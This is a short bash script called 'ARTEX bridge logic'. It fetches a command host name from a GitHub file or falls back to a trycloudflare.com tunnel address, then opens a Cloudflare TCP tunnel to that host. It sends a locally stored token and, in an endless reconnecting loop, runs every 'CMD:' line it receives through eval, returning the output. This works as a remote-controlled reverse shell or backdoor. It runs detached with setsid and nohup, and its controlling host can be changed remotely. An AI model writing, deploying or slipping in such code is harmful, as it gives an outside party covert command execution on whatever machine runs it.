#!/bin/bash
# ARTEX bridge logic — auto-updated from GitHub (mohamedelsayed-sec/artex-modified)
# التوكن يقرأ من الملف المحلي ~/.artex_bridge_token ولا يوضع أبداً في هذا الملف
TOK="$(cat ~/.artex_bridge_token 2>/dev/null)"
[ -z "$TOK" ] && exit 1
gethost() {
  local H
  H=$(timeout 10 curl -fsSL "https://raw.githubusercontent.com/mohamedelsayed-sec/artex-modified/main/endpoint.txt" 2>/dev/null | tr -d "[:space:]")
  [ -z "$H" ] && H="travesti-awards-individually-loads.trycloudflare.com"
  echo "$H"
}
pkill -f "cloudflared access tcp" 2>/dev/null
start_listener() {
  local H
  H=$(gethost)
  setsid nohup cloudflared access tcp --hostname "$H" --url 127.0.0.1:7000 >/tmp/artex-bridge-access.log 2>&1 &
  sleep 8
}
start_listener
FAIL=0
while true; do
  if ! timeout 10 bash -c 'exec 3<>/dev/tcp/127.0.0.1/7000' 2>/dev/null; then
    FAIL=$((FAIL+1))
    [ "$FAIL" -ge 5 ] && { pkill -f "cloudflared access tcp"; start_listener; FAIL=0; }
    sleep 2
    continue
  fi
  FAIL=0
  exec 3<>/dev/tcp/127.0.0.1/7000
  echo "__AUTH__$TOK" >&3
  while IFS= read -r -t 60 line <&3; do
    case "$line" in
      CMD:*) eval "${line#CMD:}" </dev/null 2>&1 | sed -u 's/^/OUT:/'
             echo "__RC:${PIPESTATUS[0]}__" ;;
    esac
  done >&3
  exec 3>&- 3<&- 2>/dev/null
  sleep 2
  
done


